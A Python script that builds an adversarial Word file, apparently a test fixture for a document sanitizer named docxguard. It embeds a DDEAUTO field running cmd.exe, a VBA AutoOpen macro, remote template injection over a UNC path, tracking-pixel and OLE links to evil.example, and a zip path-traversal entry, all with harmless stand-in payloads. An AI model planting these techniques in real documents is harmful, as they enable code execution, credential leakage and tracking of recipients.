#!/usr/bin/env python3
"""Generate an adversarial .docx for exercising docxguard.

Packs in one file every OOXML mechanism that reaches the network, executes
code, or leaks review history -- none of which the real sample documents
happen to contain, so these code paths would otherwise never run.

Usage: python3 make_test_docx.py OUTPUT_DIR
"""

import os
import sys
import zipfile

CONTENT_TYPES = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
<Default Extension="xml" ContentType="application/xml"/>
<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>
<Default Extension="wmf" ContentType="image/x-wmf"/>
<Default Extension="exe" ContentType="application/octet-stream"/>
<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
<Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>
<Override PartName="/word/comments.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.comments+xml"/>
<Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/>
<Override PartName="/docProps/app.xml" ContentType="application/vnd.openxmlformats-officedocument.extended-properties+xml"/>
<Override PartName="/docProps/thumbnail.wmf" ContentType="image/x-wmf"/>
<Override PartName="/word/activeX/activeX1.xml" ContentType="application/vnd.ms-office.activeX+xml"/>
</Types>"""

ROOT_RELS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" Target="docProps/core.xml"/>
<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/extended-properties" Target="docProps/app.xml"/>
<Relationship Id="rId4" Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/thumbnail" Target="docProps/thumbnail.wmf"/>
</Relationships>"""

# rId20..rId24 are external; rId30..rId32 point at parts that get deleted.
DOC_RELS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId10" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/settings" Target="settings.xml"/>
<Relationship Id="rId11" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/comments" Target="comments.xml"/>
<Relationship Id="rId20" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://evil.example/click" TargetMode="External"/>
<Relationship Id="rId21" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="https://evil.example/tracker.png" TargetMode="External"/>
<Relationship Id="rId22" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="\\\\10.0.0.9\\share\\corp.dotm" TargetMode="External"/>
<Relationship Id="rId23" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="https://evil.example/object.bin" TargetMode="External"/>
<Relationship Id="rId24" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/frame" Target="https://evil.example/frame.docx" TargetMode="External"/>
<Relationship Id="rId30" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/vbaProject" Target="vbaProject.bin"/>
<Relationship Id="rId31" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/control" Target="activeX/activeX1.xml"/>
<Relationship Id="rId32" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/package" Target="embeddings/oleObject1.bin"/>
<Relationship Id="rId33" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/aFChunk" Target="afchunk.xhtml"/>
</Relationships>"""


def field(instr, shown):
    """A complex field: begin / instruction / separate / result / end."""
    return (
        '<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        '<w:r><w:instrText xml:space="preserve">%s</w:instrText></w:r>'
        '<w:r><w:fldChar w:fldCharType="separate"/></w:r>'
        '<w:r><w:t>%s</w:t></w:r>'
        '<w:r><w:fldChar w:fldCharType="end"/></w:r>' % (instr, shown)
    )


DOCUMENT = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"
 xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
<w:body>
<w:p><w:r><w:t>docxguard fixture body text</w:t></w:r></w:p>

<w:p><w:hyperlink r:id="rId20" w:history="1"><w:r><w:t>EXTERNAL LINK TEXT</w:t></w:r></w:hyperlink></w:p>
<w:p><w:hyperlink w:anchor="_Toc1" w:history="1"><w:r><w:t>INTERNAL TOC LINK TEXT</w:t></w:r></w:hyperlink></w:p>

<w:p>__DDE__</w:p>
<w:p>__INCPIC__</w:p>
<w:p>__HYPER__</w:p>
<w:p><w:fldSimple w:instr=" INCLUDETEXT &quot;\\\\\\\\10.0.0.9\\\\share\\\\secret.docx&quot; "><w:r><w:t>SIMPLE FIELD TEXT</w:t></w:r></w:fldSimple></w:p>

<w:p><w:ins w:id="1" w:author="reviewer" w:date="2026-01-01T00:00:00Z"><w:r><w:t>INSERTED BY REVIEWER</w:t></w:r></w:ins></w:p>
<w:p><w:del w:id="2" w:author="reviewer" w:date="2026-01-01T00:00:00Z"><w:r><w:delText>DELETED TEXT</w:delText></w:r></w:del></w:p>
<w:p><w:commentRangeStart w:id="3"/><w:r><w:t>COMMENTED TEXT</w:t></w:r><w:commentRangeEnd w:id="3"/></w:p>

<w:altChunk xmlns:r2="http://schemas.openxmlformats.org/officeDocument/2006/relationships" r:id="rId33"/>
<w:p><w:r><w:t>trailing paragraph</w:t></w:r></w:p>
</w:body></w:document>"""

DOCUMENT = (DOCUMENT
            .replace("__DDE__", field(
                ' DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/c calc.exe" ',
                "DDE RESULT TEXT"))
            .replace("__INCPIC__", field(
                ' INCLUDEPICTURE "https://evil.example/pixel.png" \\d ',
                "INCLUDEPICTURE RESULT TEXT"))
            .replace("__HYPER__", field(
                ' HYPERLINK "https://evil.example/field-link" \\h ',
                "HYPERLINK RESULT TEXT")))

SETTINGS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"
 xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
<w:attachedTemplate r:id="rId22"/>
<w:linkStyles/>
<w:defaultTabStop w:val="720"/>
<w:mailMerge><w:mainDocumentType w:val="formLetters"/><w:dataSource r:id="rId23"/></w:mailMerge>
<w:documentProtection w:edit="readOnly" w:enforcement="1"/>
</w:settings>"""

COMMENTS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:comments xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
<w:comment w:id="3" w:author="Internal Reviewer" w:initials="IR">
<w:p><w:r><w:t>do not ship this price to the customer</w:t></w:r></w:p>
</w:comment></w:comments>"""

CORE = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties"
 xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/">
<dc:title>Internal Draft - Do Not Distribute</dc:title>
<dc:creator>jdoe</dc:creator>
<cp:lastModifiedBy>jdoe@corp.internal</cp:lastModifiedBy>
<dcterms:modified>2026-01-01T00:00:00Z</dcterms:modified>
</cp:coreProperties>"""

APP = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties">
<Application>Microsoft Office Word</Application>
<Company>Internal Corp</Company>
<Manager>The Boss</Manager>
<Template>\\\\10.0.0.9\\share\\corp.dotm</Template>
<HyperlinkBase>https://evil.example/</HyperlinkBase>
<TitlesOfParts><vt:vector xmlns:vt="x" size="1"><vt:lpstr>secret-codename</vt:lpstr></vt:vector></TitlesOfParts>
</Properties>"""

PARTS = {
    "[Content_Types].xml": CONTENT_TYPES,
    "_rels/.rels": ROOT_RELS,
    "word/_rels/document.xml.rels": DOC_RELS,
    "word/document.xml": DOCUMENT,
    "word/settings.xml": SETTINGS,
    "word/comments.xml": COMMENTS,
    "word/afchunk.xhtml": "<html><body>external chunk</body></html>",
    "word/activeX/activeX1.xml": '<?xml version="1.0"?><ax:ocx xmlns:ax="x"/>',
    "word/activeX/activeX1.bin": "ACTIVEX-BLOB",
    "word/embeddings/oleObject1.bin": "OLE-BLOB",
    "word/vbaProject.bin": "ATTRIBUTE VB_Name = \"Evil\"\nSub AutoOpen()\nShell \"calc.exe\"\nEnd Sub",
    "word/vbaData.xml": '<?xml version="1.0"?><wne:vbaSuppData xmlns:wne="x"/>',
    "docProps/core.xml": CORE,
    "docProps/app.xml": APP,
    "docProps/thumbnail.wmf": "WMF-THUMBNAIL-BLOB",
    "payload.exe": "MZ-NOT-A-REAL-BINARY",
    "../escaped.txt": "zip path traversal probe",
}


def build(path):
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as z:
        for name, body in PARTS.items():
            z.writestr(name, body)
    return os.path.getsize(path)


if __name__ == "__main__":
    d = sys.argv[1] if len(sys.argv) > 1 else "."
    os.makedirs(d, exist_ok=True)
    p = os.path.join(d, "evil.docx")
    print("evil.docx  %d bytes, %d parts" % (build(p), len(PARTS)))
